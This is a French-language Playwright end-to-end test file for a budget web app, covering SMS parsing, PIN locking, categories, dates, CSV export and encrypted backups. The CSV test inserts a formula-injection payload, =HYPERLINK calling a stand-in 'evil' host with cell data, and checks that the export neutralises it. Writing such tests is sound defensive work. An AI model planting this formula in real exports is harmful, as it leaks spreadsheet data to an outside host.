  await p.fill('#smsText', 'Vous avez envoyé 5 000 CDF à Marie Ngoy. Frais: 100 CDF. Solde: 45 000 CDF');
  await p.click('#smsGo');
  assert.equal(await p.inputValue('#amount'), '5000');
  assert.equal(await p.locator('#acc option:checked').textContent(), 'M-Pesa CDF');
  assert.equal(await p.inputValue('#note'), 'Marie Ngoy');
  assert.equal(await p.getAttribute('#tExp', 'aria-pressed'), 'true');
  assert.match(await p.innerText('#smsRes'), /Détecté : dépense de/);
  assert.equal(await p.locator('#list li.tx').count(), 0);   // rien d'enregistré avant « Ajouter »
  await p.click('#f button.primary'); await idle(p);
  assert.equal(await p.locator('#list li.tx').count(), 1);
  assert.match(flat(await p.innerText('#accs')), /45000CDF/);
  await p.fill('#smsText', 'Bonjour, votre code est 123456'); await p.click('#smsGo');
  assert.match(await p.innerText('#smsRes'), /Aucun montant/);
  await p.fill('#smsText', 'You have received USD 25.50 from John Doe'); await p.click('#smsGo');
  assert.equal(await p.getAttribute('#tInc', 'aria-pressed'), 'true');
  assert.equal(await p.locator('#acc option:checked').textContent(), 'Rawbank USD');
  await ctx.close();
});

test('verrouillage par code : activation, déverrouillage, verrou après absence, désactivation', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  p.on('dialog', d => d.accept());
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 100, cur: 'USD' });
  // format et confirmation vérifiés
  await p.fill('#pin2', '12'); await p.fill('#pin3', '12'); await p.click('#pinF button.primary');
  await waitText(p, '#pinErr', /4 à 8 chiffres/);
  await p.fill('#pin2', '2468'); await p.fill('#pin3', '1357'); await p.click('#pinF button.primary');
  assert.match(await p.innerText('#pinErr'), /ne correspondent pas/);
  await p.fill('#pin3', '2468'); await p.click('#pinF button.primary');
  await p.waitForFunction(() => /Code enregistré/.test(document.getElementById('secState').textContent));
  assert.equal(await p.locator('#pinOff').isVisible(), true);
  // le code n'est jamais enregistré en clair
  const stored = await p.evaluate(() => new Promise(res => { const r = indexedDB.open('gns-budget'); r.onsuccess = () => { try { const g = r.result.transaction('meta').objectStore('meta').get('pin'); g.onsuccess = () => res(JSON.stringify(g.result)); } catch (e) { res('err:' + e.message); } }; r.onerror = () => res('err'); }));
  assert.equal(stored.includes('2468'), false);
  // rechargement : verrouillé, mauvais code refusé, bon code accepté
  await p.reload(); await p.waitForSelector('#lock:not([hidden])');
  assert.equal(await p.evaluate(() => document.querySelector('.wrap').inert), true);
  await p.fill('#lpin', '0000'); await p.click('#lockF button.primary');
  await waitText(p, '#lockErr', /incorrect/);
  await p.fill('#lpin', '2468'); await p.click('#lockF button.primary');
  await p.waitForSelector('#lock', { state: 'hidden' });
  assert.equal(await p.evaluate(() => document.querySelector('.wrap').inert), false);
  assert.match(flat(await p.innerText('#accs')), /100,00\$US/);
  // verrouillage après plus d'une minute d'absence
  await p.evaluate(() => { window.__vs = s => { Object.defineProperty(document, 'visibilityState', { value: s, configurable: true }); document.dispatchEvent(new Event('visibilitychange')); }; });
  await p.evaluate(() => window.__vs('hidden'));
  await p.evaluate(() => { const n = Date.now.bind(Date); Date.now = () => n() + 120000; });
  await p.evaluate(() => window.__vs('visible'));
  assert.equal(await p.locator('#lock').isVisible(), true);
  await p.fill('#lpin', '2468'); await p.click('#lockF button.primary'); await p.waitForSelector('#lock', { state: 'hidden' });
  // désactivation : exige le code actuel
  await p.fill('#pin1', '9999'); await p.click('#pinOff');
  await waitText(p, '#pinErr', /incorrect/);
  await p.fill('#pin1', '2468'); await p.click('#pinOff');
  await p.waitForFunction(() => /désactivé/.test(document.getElementById('secState').textContent));
  await p.reload(); await p.waitForFunction(() => document.getElementById('local').textContent.length > 0);
  assert.equal(await p.locator('#lock').isVisible(), false);
  await ctx.close();
});

test('verrouillage : trop d\'essais bloque un moment ; « code oublié » efface les données de l\'appareil', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  p.on('dialog', d => d.accept());
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 100, cur: 'USD' });
  await p.fill('#pin2', '1111'); await p.fill('#pin3', '1111'); await p.click('#pinF button.primary');
  await p.waitForFunction(() => /Code enregistré/.test(document.getElementById('secState').textContent));
  await p.reload(); await p.waitForSelector('#lock:not([hidden])');
  for (let i = 0; i < 5; i++) { await p.fill('#lpin', '0000'); await p.click('#lockF button.primary'); await p.waitForFunction(() => document.getElementById('lpin').value === ''); }  // attend la fin de chaque vérification (PBKDF2)
  await p.fill('#lpin', '1111'); await p.click('#lockF button.primary');
  await waitText(p, '#lockErr', /Trop d'essais/);       // même le bon code est refusé pendant l'attente
  assert.equal(await p.locator('#lock').isVisible(), true);
  await p.click('#lockForgot');
  await p.fill('#forgotWord', 'EFFACER'); await p.click('#forgotGo');   // mot de confirmation exigé (voir test dédié dans pwa.test.js)
  await p.waitForSelector('#lock', { state: 'hidden' });
  assert.equal(await p.locator('#onb').isVisible(), true);            // appareil remis à zéro : assistant de première utilisation
  await p.reload(); await p.waitForSelector('#onb:not([hidden])');
  assert.equal(await p.locator('#lock').isVisible(), false);
  await ctx.close();
});

/* ---------- Gestion des catégories personnalisées ---------- */
async function addCustomExp(p, name, amount) {
  await p.click('#tExp'); await p.selectOption('#cat', '__new'); await p.fill('#amount', String(amount)); await p.fill('#newCat', name);
  await p.click('#f button.primary'); await idle(p);
}
async function catsScenario(p) {
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 500, cur: 'USD' });
  await addCustomExp(p, 'Coiffure', 15);
  await addCustomExp(p, 'Coiffure', 5);
  await p.fill('#b-Coiffure', '100'); await p.locator('#b-Coiffure').blur(); await idle(p);
  const tomorrow = isoOf(new Date(Date.now() + 2 * 864e5));
  await p.selectOption('#rcat', 'Coiffure'); await p.fill('#ramt', '8'); await p.fill('#rstart', tomorrow); await p.click('#recF button.primary'); await idle(p);
}
const catRow = (p, name) => p.locator('#catList .cat-row', { hasText: name });

test('catégories : renommer met à jour liste, budgets, tableau de bord, récurrence et survit au rechargement', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await catsScenario(p);
  assert.match(await p.innerText('#catList'), /Coiffure\s*2 opération/);
  await catRow(p, 'Coiffure').getByRole('button', { name: 'Renommer' }).click();
  // nom déjà pris ou réservé : refus, rien ne change
  await p.fill('#catEditInp', 'alimentation'); await p.click('#catSave');
  await p.waitForFunction(() => /réservé/.test(document.getElementById('catErr').textContent));
  await p.fill('#catEditInp', '   '); await p.click('#catSave');
  await p.waitForFunction(() => /Écrivez/.test(document.getElementById('catErr').textContent));
  await p.fill('#catEditInp', '  Salon  de coiffure '); await p.click('#catSave'); await idle(p);
  await p.waitForFunction(() => /renommée/.test(document.getElementById('catStatus').textContent));
  assert.match(await p.innerText('#catList'), /Salon de coiffure/);
  assert.doesNotMatch(await p.innerText('#catList'), /^Coiffure/m);
  assert.match(await p.innerText('#list'), /Salon de coiffure/);
  assert.match(flat(await p.innerText('#legend')), /Salondecoiffure20,00\$US100%/);
  assert.equal(await p.inputValue('[id="b-Salon de coiffure"]'), '100');
  assert.equal(await p.locator('[id="b-Coiffure"]').count(), 0);
  assert.ok((await p.locator('#rcat option').allTextContents()).includes('Salon de coiffure'));
  assert.match(await p.innerText('#recList'), /Salon de coiffure/);
  await p.reload(); await p.waitForFunction(() => document.getElementById('local').textContent.length > 0);
  assert.match(await p.innerText('#catList'), /Salon de coiffure/);
  assert.match(await p.innerText('#list'), /Salon de coiffure/);
  assert.equal(await p.inputValue('[id="b-Salon de coiffure"]'), '100');
  assert.match(await p.innerText('#recList'), /Salon de coiffure/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('catégories : doublon (casse différente) refusé, annulation sans effet', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 500, cur: 'USD' });
  await addCustomExp(p, 'Coiffure', 15); await addCustomExp(p, 'Tontine', 5);
  await catRow(p, 'Coiffure').getByRole('button', { name: 'Renommer' }).click();
  await p.fill('#catEditInp', 'TONTINE'); await p.click('#catSave');
  await p.waitForFunction(() => /déjà/.test(document.getElementById('catErr').textContent));
  await p.getByRole('button', { name: 'Annuler' }).click();
  assert.equal(await p.locator('#catEditInp').count(), 0);
  assert.equal(await p.locator('#catList .cat-row').count(), 2);
  await ctx.close();
});

test('catégories : suppression avec confirmation, opérations déplacées dans « Autre », budget supprimé', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await catsScenario(p);
  const msgs = [];
  p.once('dialog', d => { msgs.push(d.message()); d.dismiss(); });
  await catRow(p, 'Coiffure').getByRole('button', { name: 'Supprimer' }).click();
  await p.waitForTimeout(150);
  assert.match(msgs[0], /2 opération\(s\) et 1 règle/);
  assert.match(await p.innerText('#catList'), /Coiffure/);   // refus : rien n'a bougé
  assert.match(await p.innerText('#list'), /Coiffure/);
  p.once('dialog', d => d.accept());
  await catRow(p, 'Coiffure').getByRole('button', { name: 'Supprimer' }).click(); await idle(p);
  await p.waitForFunction(() => /supprimée/.test(document.getElementById('catStatus').textContent));
  assert.doesNotMatch(await p.innerText('#catList'), /Coiffure/);
  assert.match(await p.innerText('#list'), /Autre/);
  assert.doesNotMatch(await p.innerText('#list'), /Coiffure/);
  assert.match(flat(await p.innerText('#legend')), /Autres20,00\$US100%/);
  assert.equal(await p.locator('[id="b-Coiffure"]').count(), 0);
  assert.equal(await p.locator('#cat option[value="Coiffure"]').count(), 0);
  assert.doesNotMatch(await p.innerText('#recList'), /Coiffure/);
  await p.reload(); await p.waitForFunction(() => document.getElementById('local').textContent.length > 0);
  assert.match(await p.innerText('#catList'), /Aucune catégorie personnalisée/);
  assert.match(flat(await p.innerText('#legend')), /Autres20,00\$US100%/);
  assert.equal(await p.locator('[id="b-Coiffure"]').count(), 0);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('catégories : suppression directe d\'une catégorie sans opération (pas de confirmation)', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 500, cur: 'USD' });
  await addCustomExp(p, 'Tontine', 5);
  await p.locator('#list li.tx button').first().click(); await idle(p);   // l'opération disparaît, la catégorie reste
  assert.match(await p.innerText('#catList'), /Tontine\s*0 opération/);
  let asked = false; p.on('dialog', d => { asked = true; d.accept(); });
  await catRow(p, 'Tontine').getByRole('button', { name: 'Supprimer' }).click(); await idle(p);
  await p.waitForFunction(() => /Aucune catégorie personnalisée/.test(document.getElementById('catList').textContent));
  assert.equal(asked, false);
  await ctx.close();
});

test('catégories : interface mobile 390 px, clair et sombre, cibles ≥ 44 px, sans débordement', async () => {
  for (const scheme of ['light', 'dark']) {
    const ctx = await browser.newContext({ viewport: { width: 390, height: 800 }, colorScheme: scheme }); const p = await open(ctx);
    await catsScenario(p);
    await catRow(p, 'Coiffure').getByRole('button', { name: 'Renommer' }).click();
    for (const sel of ['#catList input', '#catList button']) {
      for (const b of await p.locator(sel).all()) assert.ok((await b.boundingBox()).height >= 43.5, sel);
    }
    const over = await p.evaluate(() => { const r = document.getElementById('catList').getBoundingClientRect(); return [document.documentElement.scrollWidth - innerWidth, [...document.querySelectorAll('#catList *')].filter(e => e.getBoundingClientRect().right > r.right + 1).length]; });
    assert.deepEqual(over, [0, 0]);
    if (process.env.GNS_SHOTS) await p.locator('#settings').screenshot({ path: path.join(process.env.GNS_SHOTS, `cats-${scheme}-mobile.png`) });
    await ctx.close();
  }
});

/* ---------- Exactitude : jour local, CSV, restauration chiffrée, phrase secrète, annulation ---------- */

test('jour local : à 00:30 en Afrique/Lubumbashi (22:30 UTC), la date, le mois et la naissance max sont ceux du jour local', async () => {
  const ctx = await browser.newContext({ timezoneId: 'Africa/Lubumbashi' });
  await ctx.clock.install({ time: new Date('2026-03-01T22:30:00Z') });
  const p = await open(ctx, null, { onboarding: true });
  assert.equal(await p.getAttribute('#obirth', 'max'), '2026-03-02');   // avant la correction : 2026-03-01
  await skipOnboarding(p);
  assert.equal(await p.inputValue('#date'), '2026-03-02');
  assert.equal(await p.inputValue('#month'), '2026-03');
  await addAccount(p, { kind: 'cash', prov: 'Portefeuille', name: 'Caisse', bal: 50, cur: 'USD' });
  await addTx(p, { type: 'exp', acc: 'Caisse', amount: 5 });
  assert.match(await p.innerText('#list'), /02\/03\/2026/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('jour local : le champ date et le mois suivent le passage de minuit quand l\'application revient au premier plan', async () => {
  const ctx = await browser.newContext({ timezoneId: 'Africa/Lubumbashi' });
  await ctx.clock.install({ time: new Date('2026-03-31T21:30:00Z') });   // 23:30 le 31 mars
  const p = await open(ctx);
  assert.equal(await p.inputValue('#date'), '2026-03-31');
  assert.equal(await p.inputValue('#month'), '2026-03');
  await p.evaluate(() => { Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => 'hidden' }); document.dispatchEvent(new Event('visibilitychange')); });
  await ctx.clock.setSystemTime(new Date('2026-03-31T22:10:00Z'));   // 00:10 le 1er avril
  await p.evaluate(() => { Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => 'visible' }); document.dispatchEvent(new Event('visibilitychange')); });
  assert.equal(await p.inputValue('#date'), '2026-04-01');
  assert.equal(await p.inputValue('#month'), '2026-04');
  await ctx.close();
});

test('CSV copié : formule neutralisée, séparateur point-virgule mémorisé', async () => {
  const ctx = await browser.newContext({ permissions: ['clipboard-read', 'clipboard-write'] }); const p = await open(ctx);
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 500, cur: 'USD' });
  await p.click('#tExp'); await p.fill('#amount', '12.5'); await p.fill('#note', '=HYPERLINK("http://evil/?"&A1,"x")'); await p.click('#f button.primary'); await idle(p);
  await p.click('#csv');
  let csv = await p.evaluate(() => navigator.clipboard.readText());
  assert.match(csv, /,12\.5,"'=HYPERLINK\(""http:\/\/evil\/\?""&A1,""x""\)"/);
  await p.selectOption('#csvSep', ';'); await idle(p);
  await p.click('#csv');
  csv = await p.evaluate(() => navigator.clipboard.readText());
  assert.match(csv, /^date;type;/);
  assert.match(csv, /;12,5;"'=HYPERLINK\(""http:\/\/evil\/\?""&A1,""x""\)"/);
  await p.reload(); await p.waitForFunction(() => document.getElementById('local').textContent.length > 0);
  assert.equal(await p.inputValue('#csvSep'), ';');
  await ctx.close();
});

test('assistant : restaurer une sauvegarde CHIFFRÉE (phrase visible, mauvaise phrase refusée, nouvelle tentative)', async () => {
  const ctx = await browser.newContext({ acceptDownloads: true }); const a = await open(ctx);
  await scenario(a);
  await a.fill('#pass', 'phrase secrète'); await a.fill('#pass2', 'phrase secrète');
  const [dl] = await Promise.all([a.waitForEvent('download'), a.click('#bak')]);
  const file = path.join(os.tmpdir(), 'gns-e2e-enc-' + Date.now() + '.json'); await dl.saveAs(file);
  assert.equal(JSON.parse(fs.readFileSync(file, 'utf8')).enc, 1);

  const ctx2 = await browser.newContext(); const q = await open(ctx2, null, { onboarding: true });
  assert.equal(await q.locator('#onb').isVisible(), true);
  await q.setInputFiles('#rstf', file);
  await q.waitForSelector('#onbPass', { state: 'visible' });   // dans le dialogue, pas derrière
  assert.match(await q.innerText('#onbRErr'), /chiffrée/);
  await q.fill('#onbPass', 'mauvaise'); await q.press('#onbPass', 'Enter');
  await q.waitForFunction(() => /incorrecte/.test(document.getElementById('onbRErr').textContent));
  assert.equal(await q.locator('#onbRErr').isVisible(), true);
  assert.equal(await q.locator('#onb').isVisible(), true);
  await q.fill('#onbPass', 'phrase secrète'); await q.press('#onbPass', 'Enter');
  await q.waitForFunction(() => document.getElementById('onb').hidden);
  await expectScenario(q);
  await ctx.close(); await ctx2.close(); fs.unlinkSync(file);
});

test('assistant : un fichier invalide affiche une erreur visible dans le dialogue', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx, null, { onboarding: true });
  const f = path.join(os.tmpdir(), 'gns-e2e-bad-' + Date.now() + '.json'); fs.writeFileSync(f, 'pas du json');
  await p.setInputFiles('#rstf', f);
  await p.waitForFunction(() => document.getElementById('onbErr1').textContent.length > 0);
  assert.equal(await p.locator('#onbErr1').isVisible(), true);
  assert.equal(await p.locator('#onb').isVisible(), true);
  await ctx.close(); fs.unlinkSync(f);
});

test('phrase secrète : confirmation exigée, vérification avant envoi, jamais d\'envoi en clair ensuite', async () => {
  const drive = fakeDrive();
  const a = await openWithDrive(drive);
  await scenario(a.p);
  // (a) deux saisies différentes : rien n'est envoyé
  await a.p.fill('#pass', 'abc123'); await a.p.fill('#pass2', 'abc124');
  await a.p.click('#dsave'); await bstatus(a.p, /ne sont pas identiques/);
  assert.equal(drive.writes, 0);
  // (b) la relecture (déchiffrement) échoue : rien n'est envoyé
  await a.p.fill('#pass2', 'abc123');
  await a.p.evaluate(() => { window.__dec = GNSCrypto.decrypt; GNSCrypto.decrypt = async () => { throw new Error('bad-passphrase'); }; });
  await a.p.click('#dsave'); await bstatus(a.p, /Vérification du chiffrement impossible/);
  assert.equal(drive.writes, 0);
  await a.p.evaluate(() => { GNSCrypto.decrypt = window.__dec; });
  await a.p.click('#dsave'); await bstatus(a.p, /chiffrée/);
  assert.equal(drive.writes, 1); assert.equal(JSON.parse(drive.text).enc, 1);
  // (c) phrase vidée : la sauvegarde automatique se met en pause, rien en clair
  await a.p.fill('#pass2', ''); await a.p.fill('#pass', '');
  await addTx(a.p, { type: 'exp', acc: 'Rawbank USD', amount: 3 });
  await a.p.waitForFunction(() => /en pause/.test(document.getElementById('dstate').textContent));
  await new Promise(r => setTimeout(r, 600));
  assert.equal(drive.writes, 1); assert.equal(JSON.parse(drive.text).enc, 1);
  // l'information survit au rechargement (la phrase, non) : envoi manuel refusé
  await a.p.reload(); await a.p.waitForFunction(() => document.getElementById('local').textContent.length > 0);
  await a.p.waitForFunction(() => !document.getElementById('encOffW').hidden);
  await a.p.click('#dsave'); await bstatus(a.p, /sont chiffrées mais la phrase secrète est vide/);
  assert.equal(drive.writes, 1); assert.equal(JSON.parse(drive.text).enc, 1);
  // sortie explicite : « Ne plus chiffrer »
  await a.p.click('#encOff'); await bstatus(a.p, /ne seront plus chiffrées/);
  await a.p.click('#dsave'); await bstatus(a.p, /existe déjà|envoyée/);
  await a.ctx.close();
});

test('suppression d\'une opération : barre « Annuler » (8 s), libellés accessibles uniques', async () => {
  const ctx = await browser.newContext(); const p = await open(ctx);
  await addAccount(p, { kind: 'bank', prov: 'Rawbank', name: 'Rawbank USD', bal: 500, cur: 'USD' });
  await addTx(p, { type: 'exp', acc: 'Rawbank USD', amount: 7 });
  await addTx(p, { type: 'exp', acc: 'Rawbank USD', amount: 9 });
  const labels = await p.locator('#list button.ghost').evaluateAll(b => b.map(x => x.getAttribute('aria-label')));
  assert.equal(labels.length, 2); assert.equal(new Set(labels).size, 2);
  assert.ok(labels.every(l => /Supprimer l'opération/.test(l)) && labels.some(l => /9,00/.test(l)) && labels.some(l => /7,00/.test(l)));
  assert.equal(await p.locator('#delBar').isVisible(), false);
  await p.locator('#list button.ghost').first().click(); await idle(p);
  assert.equal(await p.locator('#list li.tx').count(), 1);
  assert.equal(await p.locator('#delBar').isVisible(), true);
  assert.match(await p.innerText('#delBar'), /Opération supprimée/);
  assert.equal(await p.getAttribute('#delBar', 'aria-live'), 'polite');
  await p.click('#delUndo'); await idle(p);
  assert.equal(await p.locator('#list li.tx').count(), 2);
  assert.equal(await p.locator('#delBar').isVisible(), false);
  await p.reload(); await p.waitForFunction(() => document.getElementById('accs').children.length === 1);
  assert.equal(await p.locator('#list li.tx').count(), 2);
  // sans action, la barre disparaît après ~8 s et la suppression reste effective
  await p.locator('#list button.ghost').first().click(); await idle(p);
  await p.waitForSelector('#delBar', { state: 'hidden', timeout: 12000 });
  assert.equal(await p.locator('#list li.tx').count(), 1);
  await ctx.close();
});
